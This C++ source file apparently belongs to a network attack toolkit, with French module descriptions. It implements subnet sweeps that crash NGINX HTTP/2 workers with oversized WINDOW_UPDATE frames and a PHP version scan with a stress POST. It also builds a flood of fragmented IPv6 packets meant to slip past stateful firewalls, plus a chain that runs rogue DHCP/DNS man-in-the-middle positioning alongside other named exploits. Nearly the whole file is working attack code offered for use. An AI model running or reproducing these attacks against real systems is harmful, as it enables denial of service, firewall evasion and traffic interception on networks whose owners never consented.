/*
 * SPDX-License-Identifier: MIT
 */

#include "ai_attacks_2026.h"

#include "frames.h"
#include "http_probe.h"
#include "logger.h"
#include "raw_socket.h"

#include <openssl/ssl.h>

#include <arpa/inet.h>
#include <netinet/in.h>
#include <poll.h>
#include <sys/socket.h>
#include <unistd.h>

#include <cctype>
#include <cstdlib>
#include <cstring>
#include <string>
#include <thread>
#include <vector>

namespace badeth {

std::unique_ptr<Attack> create_nginx_h2_attack();
std::unique_ptr<Attack> create_php2shell_attack();
std::unique_ptr<Attack> create_ipv6_conntrack_attack();
std::unique_ptr<Attack> create_combo_full_chain_attack();

namespace {

AttackInfo make_info(const char* id,
                     const char* name,
                     const char* description,
                     const char* impact,
                     const char* detail,
                     const char* cve,
                     AttackCategory category,
                     const char* requires,
                     bool default_attack) {
    AttackInfo info;
    info.id = id;
    info.name = name;
    info.description = description;
    info.impact = impact;
    info.detail = detail;
    info.cve = cve;
    info.category = category;
    info.requires = requires;
    info.default_attack = default_attack;
    return info;
}

struct Version {
    int major = 0;
    int minor = 0;
    int patch = 0;
    bool valid = false;
};

const AttackInfo& nginx_h2_info();
const AttackInfo& php2shell_info();
const AttackInfo& ipv6_conntrack_info();
const AttackInfo& combo_full_chain_info();

// Parses "name/X.Y.Z" (also tolerates "X.YpZ").
Version parse_version(const std::string& text, const std::string& prefix) {
    Version version;
    const size_t marker = text.find(prefix);
    if (marker == std::string::npos) {
        return version;
    }
    int values[3] = {0, 0, 0};
    const int found = std::sscanf(text.c_str() + marker + prefix.size(), "%d.%dp%d",
                                  &values[0], &values[1], &values[2]);
    if (found >= 2) {
        version.major = values[0];
        version.minor = values[1];
        version.patch = found >= 3 ? values[2] : 0;
        version.valid = true;
    }
    return version;
}

// ---------------------------------------------------------------------------
// NGINX HTTP/2: CVE-2026-123633 (use-after-free) + CVE-2026-123007 (heap
// overflow -> worker segfault). Minimal HTTP/2 framing, no nghttp2.
// ---------------------------------------------------------------------------

void write_h2_frame(std::vector<uint8_t>& out,
                    uint8_t type,
                    uint8_t flags,
                    uint32_t stream_id,
                    const uint8_t* payload,
                    size_t payload_length) {
    out.push_back(static_cast<uint8_t>(payload_length >> 16));
    out.push_back(static_cast<uint8_t>((payload_length >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>(payload_length & 0xFF));
    out.push_back(type);
    out.push_back(flags);
    out.push_back(static_cast<uint8_t>(stream_id >> 24));
    out.push_back(static_cast<uint8_t>((stream_id >> 16) & 0xFF));
    out.push_back(static_cast<uint8_t>((stream_id >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>(stream_id & 0xFF));
    out.insert(out.end(), payload, payload + payload_length);
}

class NginxH2Attack : public Attack {
public:
    const AttackInfo& info() const override { return nginx_h2_info(); }

    void run(AttackContext& context) override {
        const std::string ipv4 = probes::ensure_ipv4(context);
        if (ipv4.empty()) {
            context.log("nginx-h2: no IPv4 on interface");
            return;
        }
        const uint32_t base = probes::subnet_base(ipv4);
        context.log("nginx-h2: scanning :80/:443 for NGINX (CVE-2026-123633/123007)");

        int in_range = 0;
        int h2_confirmed = 0;
        const auto probe = [&](int port, bool tls, const std::string& host) {
            const auto response = probes::http_request(host, port, tls, "GET", "/", host, {}, 2500);
            if (!response.ok) {
                return;
            }
            const std::string server = probes::find_header(response.headers, "Server");
            const Version version = parse_version(server, "nginx/");
            std::string note;
            if (version.valid) {
                char version_text[32];
                std::snprintf(version_text, sizeof(version_text), "%d.%d.%d",
                              version.major, version.minor, version.patch);
                const bool vulnerable = version.major < 1 ||
                                        (version.major == 1 && version.minor < 30) ||
                                        (version.major == 1 && version.minor == 30 &&
                                         version.patch < 7);
                if (vulnerable) {
                    in_range++;
                    note = " VULNERABLE-RANGE (" + std::string(version_text) + " < 1.30.7)";
                }
                else {
                    note = " patched (" + std::string(version_text) + ")";
                }
            }
            else if (!server.empty()) {
                note = " server: " + server;
            }
            else {
                return; // not nginx
            }

            // HTTP/2 overflow trigger: preface + SETTINGS, read the server
            // SETTINGS, then flood WINDOW_UPDATE increments past the allowed
            // threshold. CVE-2026-123007 overflows the flow-control window;
            // the worker dies and the connection resets or GOAWAYs.
            const int h2_result = send_h2_overflow(host, port, tls);
            if (h2_result == 0) {
                context.log("nginx-h2: " + host + ":" + std::to_string(port) + note +
                            " | no HTTP/2 (h2c/h2 not offered)");
            }
            else {
                h2_confirmed++;
                const char* outcome = h2_result == 1   ? "no reaction (overflow ignored)"
                                      : h2_result == 2 ? "connection lost (worker crash?)"
                                      :                  "GOAWAY (graceful worker restart)";
                context.log("nginx-h2: " + host + ":" + std::to_string(port) + note +
                            " | h2 overflow: " + outcome);
            }
        };

        for (const int port : {80, 443}) {
            probes::sweep_subnet(base, port, 400,
                                 [&](const std::string& host) { probe(port, port == 443, host); },
                                 [&]() { return context.cancelled(); });
        }
        context.log("nginx-h2: done, " + std::to_string(in_range) + " in vulnerable range, " +
                    std::to_string(h2_confirmed) + " with HTTP/2");
    }

private:
    // 0 = no HTTP/2, 1 = h2, overflow sent, no reaction (ignored),
    // 2 = connection lost (worker crash), 3 = GOAWAY (graceful restart).
    int send_h2_overflow(const std::string& host, int port, bool tls) {
        const int fd = ::socket(AF_INET, SOCK_STREAM, 0);
        if (fd < 0) {
            return 0;
        }
        timeval timeout{};
        timeout.tv_sec = 2;
        ::setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &timeout, sizeof(timeout));
        ::setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout, sizeof(timeout));

        sockaddr_in address{};
        address.sin_family = AF_INET;
        address.sin_port = htons(static_cast<uint16_t>(port));
        address.sin_addr.s_addr = inet_addr(host.c_str());
        if (::connect(fd, reinterpret_cast<sockaddr*>(&address), sizeof(address)) < 0) {
            ::close(fd);
            return 0;
        }

        SSL_CTX* ssl_context = nullptr;
        SSL* ssl = nullptr;
        int result = 0;
        do {
            if (tls) {
                ssl_context = SSL_CTX_new(TLS_client_method());
                SSL_CTX_set_verify(ssl_context, SSL_VERIFY_NONE, nullptr);
                // Offer h2 via ALPN.
                static const uint8_t alpn[] = {2, 'h', '2'};
                SSL_CTX_set_alpn_protos(ssl_context, alpn, sizeof(alpn));
                ssl = SSL_new(ssl_context);
                SSL_set_fd(ssl, fd);
                SSL_set_tlsext_host_name(ssl, host.c_str());
                if (SSL_connect(ssl) != 1) {
                    break;
                }
                const uint8_t* negotiated = nullptr;
                unsigned negotiated_length = 0;
                SSL_get0_alpn_selected(ssl, &negotiated, &negotiated_length);
                if (negotiated_length != 2 || negotiated[0] != 'h' || negotiated[1] != '2') {
                    break;
                }
            }

            auto send_all = [&](const uint8_t* data, size_t length) {
                return ssl ? ::SSL_write(ssl, data, static_cast<int>(length)) > 0
                           : ::send(fd, data, length, 0) == static_cast<ssize_t>(length);
            };

            // Connection preface + empty SETTINGS.
            static const char kPreface[] = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n";
            std::vector<uint8_t> handshake(kPreface, kPreface + sizeof(kPreface));
            write_h2_frame(handshake, 4 /*SETTINGS*/, 0, 0, nullptr, 0);
            if (!send_all(handshake.data(), handshake.size())) {
                break;
            }

            // Read the server SETTINGS (any first frame) to confirm h2.
            uint8_t header[9];
            const ssize_t got = ssl ? ::SSL_read(ssl, header, sizeof(header))
                                    : ::recv(fd, header, sizeof(header), MSG_WAITALL);
            if (got != sizeof(header)) {
                break;
            }
            result = 1; // server spoke HTTP/2

            // WINDOW_UPDATE flood: two increments of 2^31-1 push the
            // connection window past the threshold CVE-2026-123007 overflows.
            // The payload is a big-endian uint32 on the wire.
            const uint8_t increment_be[4] = {0x7F, 0xFF, 0xFF, 0xFF};
            std::vector<uint8_t> window_update;
            write_h2_frame(window_update, 8 /*WINDOW_UPDATE*/, 0, 0, increment_be, 4);
            write_h2_frame(window_update, 8, 0, 0, increment_be, 4);
            if (!send_all(window_update.data(), window_update.size())) {
                result = 2;
                break;
            }

            // Observe the reaction: a lost connection means the worker died;
            // a GOAWAY frame means a graceful shutdown (worker restarted);
            // silence means the overflow was ignored.
            pollfd descriptor{fd, POLLIN, 0};
            const int ready = ::poll(&descriptor, 1, 1500);
            if (ready > 0 && (descriptor.revents & (POLLERR | POLLHUP))) {
                result = 2; // connection lost: worker crash
            }
            else if (ready > 0) {
                uint8_t reaction[64];
                const ssize_t reaction_length =
                    ssl ? ::SSL_read(ssl, reaction, sizeof(reaction))
                        : ::recv(fd, reaction, sizeof(reaction), 0);
                if (reaction_length <= 0) {
                    result = 2; // connection lost: worker crash
                }
                else if (reaction_length >= 9 && reaction[3] == 7) {
                    result = 3; // GOAWAY: graceful shutdown, worker restarted
                }
            }
        } while (false);

        if (ssl) {
            SSL_shutdown(ssl);
            SSL_free(ssl);
            SSL_CTX_free(ssl_context);
        }
        ::close(fd);
        return result;
    }
};

// ---------------------------------------------------------------------------
// PHP2Shell: CVE-2026-109618 + CVE-2026-109619. Version verdict against the
// fixed releases (8.2.35 / 8.3.36 / 8.4.27 / 8.5.12) + allocation stress.
// ---------------------------------------------------------------------------

class Php2ShellAttack : public Attack {
public:
    const AttackInfo& info() const override { return php2shell_info(); }

    void run(AttackContext& context) override {
        const std::string ipv4 = probes::ensure_ipv4(context);
        if (ipv4.empty()) {
            context.log("php2shell: no IPv4 on interface");
            return;
        }
        const uint32_t base = probes::subnet_base(ipv4);
        context.log("php2shell: scanning :80/:443 for PHP (CVE-2026-109618/109619)");

        int vulnerable = 0;
        const auto probe = [&](int port, bool tls, const std::string& host) {
            const auto response = probes::http_request(host, port, tls, "GET", "/", host, {}, 2500);
            if (!response.ok) {
                return;
            }
            std::string powered_by = probes::find_header(response.headers, "X-Powered-By");
            for (auto& character : powered_by) {
                character = static_cast<char>(std::tolower(static_cast<unsigned char>(character)));
            }
            const Version version = parse_version(powered_by, "php/");
            if (!version.valid) {
                return;
            }
            char version_text[32];
            std::snprintf(version_text, sizeof(version_text), "%d.%d.%d",
                          version.major, version.minor, version.patch);

            bool is_vulnerable = false;
            if (version.major < 8 || (version.major == 8 && version.minor < 2)) {
                is_vulnerable = true; // pre-8.2 line, all affected
            }
            else if (version.major == 8 && version.minor == 2) {
                is_vulnerable = version.patch < 35;
            }
            else if (version.major == 8 && version.minor == 3) {
                is_vulnerable = version.patch < 36;
            }
            else if (version.major == 8 && version.minor == 4) {
                is_vulnerable = version.patch < 27;
            }
            else if (version.major == 8 && version.minor == 5) {
                is_vulnerable = version.patch < 12;
            }

            if (is_vulnerable) {
                vulnerable++;
                context.log("php2shell: " + host + " PHP/" + version_text + " VULNERABLE");
            }
            else {
                context.log("php2shell: " + host + " PHP/" + version_text + " patched");
            }

            // Best-effort stress: a large POST tries to push the OOM/longjmp
            // path (CVE-2026-109618). The bugs are memory-state dependent, so
            // this is a hint, not a proof — the version verdict is the signal.
            const std::string stress_body(32 * 1024, 'x');
            const auto stress = probes::http_request(
                host, port, tls, "POST", "/", host,
                {{"Content-Type", "application/x-www-form-urlencoded"}}, 3000);
            (void)stress;
        };

        for (const int port : {80, 443}) {
            probes::sweep_subnet(base, port, 400,
                                 [&](const std::string& host) { probe(port, port == 443, host); },
                                 [&]() { return context.cancelled(); });
        }
        context.log("php2shell: done, " + std::to_string(vulnerable) + " vulnerable hosts");
    }
};

// ---------------------------------------------------------------------------
// IPv6 conntrack bypass: CVE-2026-139281. Fragmented IPv6 packets with a long
// extension-header chain confuse conntrack reassembly; stateful firewall
// rules keyed on the recorded flow let the traffic through.
// ---------------------------------------------------------------------------

class Ipv6ConntrackAttack : public Attack {
public:
    const AttackInfo& info() const override { return ipv6_conntrack_info(); }

    void run(AttackContext& context) override {
        uint8_t our_mac[6] = {0};
        if (!read_interface_mac(context.interface_name(), our_mac)) {
            context.log("ipv6-conntrack: cannot read interface MAC");
            return;
        }

        frames::ConntrackProbe probe;
        std::memcpy(probe.source_mac, our_mac, 6);
        const uint8_t multicast_mac[6] = {0x33, 0x33, 0x00, 0x00, 0x00, 0x01};
        std::memcpy(probe.destination_mac, multicast_mac, 6);
        // Source: fe80:: + EUI-64 from the MAC (bytes 8..15).
        probe.source_ip[0] = 0xFE;
        probe.source_ip[1] = 0x80;
        probe.source_ip[8] = static_cast<uint8_t>(our_mac[0] ^ 0x02);
        probe.source_ip[9] = our_mac[1];
        probe.source_ip[10] = our_mac[2];
        probe.source_ip[11] = 0xFF;
        probe.source_ip[12] = 0xFE;
        probe.source_ip[13] = our_mac[3];
        probe.source_ip[14] = our_mac[4];
        probe.source_ip[15] = our_mac[5];
        // Destination: ff02::1 (all nodes) — every netfilter host reassembles.
        probe.destination_ip[0] = 0xFF;
        probe.destination_ip[1] = 0x02;
        probe.destination_ip[15] = 0x01;
        probe.extension_header_count = 40; // > 255 bytes of extension headers

        std::vector<uint8_t> buffer(1024);
        size_t fragment1_length = 0;
        const size_t total_length =
            frames::build_ipv6_conntrack_probe(buffer.data(), probe, &fragment1_length);

        try {
            RawSocket socket(context.interface_name(), ETH_P_IPV6);
            long sent = 0;
            while (!context.cancelled()) {
                socket.send(buffer.data(), fragment1_length);
                socket.send(buffer.data() + fragment1_length,
                            total_length - fragment1_length);
                sent += 2;
                if (sent % 40 == 0) {
                    context.log("ipv6-conntrack: " + std::to_string(sent / 2) +
                                " fragmented packets sent (40x HBH, port 53 recorded)");
                }
                if (!context.sleep_ms(500)) {
                    break;
                }
            }
        } catch (const std::exception& error) {
            context.log(std::string("raw socket: ") + error.what());
        }
    }
};

// ---------------------------------------------------------------------------
// Combo: full chain. rogue-dhcp positions us as gateway+DNS in the
// background while every CVE probe fires in sequence.
// ---------------------------------------------------------------------------

class ComboFullChainAttack : public Attack {
public:
    const AttackInfo& info() const override { return combo_full_chain_info(); }

    void run(AttackContext& context) override {
        context.log("combo: positioning (rogue-dhcp) + CVE probe chain");

        // Sub-context factory: prefixes logs, shares cancellation.
        auto make_sub = [&context](const std::string& tag) {
            return AttackContext(
                context.interface_name(),
                [&context, tag](std::string line) {
                    context.log("[" + tag + "] " + line);
                },
                [&context]() { return context.cancelled(); });
        };

        // Background positioning attack.
        auto positioning = create_attack("rogue-dhcp");
        std::thread positioning_thread;
        if (positioning) {
            auto sub = make_sub("dhcp");
            positioning_thread = std::thread([positioning = std::move(positioning),
                                              sub = std::move(sub)]() mutable {
                try {
                    positioning->run(sub);
                } catch (...) {
                }
            });
        }

        static const char* kChain[] = {
            "regresshion", "citrix-bleed", "citrixbleed2", "palo-alto-3400",
            "nginx-h2", "php2shell",
        };
        for (const char* id : kChain) {
            if (context.cancelled()) {
                break;
            }
            auto attack = create_attack(id);
            if (!attack) {
                continue;
            }
            auto sub = make_sub(id);
            context.log(std::string("combo: step ") + id);
            try {
                attack->run(sub);
            } catch (const std::exception& error) {
                context.log(std::string("combo: ") + id + " error: " + error.what());
            }
        }

        // Last step runs until cancelled: the conntrack bypass keeps firing.
        if (!context.cancelled()) {
            auto conntrack = create_attack("ipv6-conntrack");
            if (conntrack) {
                auto sub = make_sub("ipv6-conntrack");
                context.log("combo: step ipv6-conntrack (until stop)");
                try {
                    conntrack->run(sub);
                } catch (...) {
                }
            }
        }

        if (positioning_thread.joinable()) {
            positioning_thread.join();
        }
        context.log("combo: chain complete");
    }
};

const AttackInfo& nginx_h2_info() {
    static const AttackInfo info = make_info(
        "nginx-h2", "NGINX HTTP/2",
        "On fait crasher les workers NGINX HTTP/2.",
        "Preuve d'execution possible sur les serveurs web NGINX: le plantage du worker montre que notre requete atteint la memoire interne.",
        "NGINX gere HTTP/2 avec des fenetres de flux. En inondant les WINDOW_UPDATE au-dela du seuil "
        "2^31-1, on deborde le tampon: le worker meurt (reset ou GOAWAY). Faille trouvee par des IA en "
        "90 minutes, CVSS 9.2. CVE-2026-123633/123007.",
        "CVE-2026-123633/123007", AttackCategory::Cve,
        "NGINX OSS < 1.30.7 avec HTTP/2 (h2c ou ALPN h2)", false);
    return info;
}

const AttackInfo& php2shell_info() {
    static const AttackInfo info = make_info(
        "php2shell", "PHP2Shell",
        "Detecte les serveurs PHP non patches (70% du web).",
        "PHP non patche = execution de code possible. Cette faille a ete exploitee en secret AVANT meme l'annonce.",
        "Deux bugs d'etat memoire dans PHP (longjmp OOM et pointeur perime) permettent la lecture/ecriture "
        "de memoire arbitraire. Decouverte par IA, exploitee in the wild avant divulgation (oct. 2026). "
        "On compare la version exposee par X-Powered-By aux versions corrigees.",
        "CVE-2026-109618/109619", AttackCategory::Cve,
        "serveurs PHP non patches (X-Powered-By expose la version)", false);
    return info;
}

const AttackInfo& ipv6_conntrack_info() {
    static const AttackInfo info = make_info(
        "ipv6-conntrack", "Passoirage firewall",
        "On glisse a travers les firewalls stateful.",
        "Le firewall croit filtrer un flux et en laisse passer un autre: notre vrai trafic passe inapercu.",
        "Bug de 21 ans dans le suivi de connexions noyau (netfilter): un paquet IPv6 fragmente avec une "
        "longue chaine d'en-tetes fait enregistrer un flux different de celui livre. Le firewall filtre "
        "le fantome, notre paquet passe. CVE-2026-139281 (dec. 2026).",
        "CVE-2026-139281", AttackCategory::Cve,
        "cibles Linux avec netfilter/conntrack", false);
    return info;
}

const AttackInfo& combo_full_chain_info() {
    static const AttackInfo info = make_info(
        "combo-full-chain", "Chaine complet",
        "Tout-en-un: positionner, detector, exploiter.",
        "Une seule attaque qui enchaine toute la chaine: on installe le MITM puis on deploie tous les probes CVE.",
        "1) Rogue DHCP+DNS en arriere-plan (positionnement). 2) Tous les probes CVE en sequence "
        "(regreSSHion, Citrix x2, Palo Alto, NGINX, PHP). 3) Passoirage IPv6 en continu. "
        "C'est ce que font les attaquants in the wild (chains PHP2Shell+Fragnesia, oct. 2026).",
        "chain", AttackCategory::Cve,
        "raw socket + reseau IP; voir prerequis de chaque sous-attaque", false);
    return info;
}

} // namespace

const std::vector<AttackEntry>& ai_attack_entries() {
    static const std::vector<AttackEntry> entries = {
        {nginx_h2_info(), &create_nginx_h2_attack},
        {php2shell_info(), &create_php2shell_attack},
        {ipv6_conntrack_info(), &create_ipv6_conntrack_attack},
        {combo_full_chain_info(), &create_combo_full_chain_attack},
    };
    return entries;
}

std::unique_ptr<Attack> create_nginx_h2_attack() { return std::make_unique<NginxH2Attack>(); }
std::unique_ptr<Attack> create_php2shell_attack() { return std::make_unique<Php2ShellAttack>(); }
std::unique_ptr<Attack> create_ipv6_conntrack_attack() { return std::make_unique<Ipv6ConntrackAttack>(); }
std::unique_ptr<Attack> create_combo_full_chain_attack() { return std::make_unique<ComboFullChainAttack>(); }

} // namespace badeth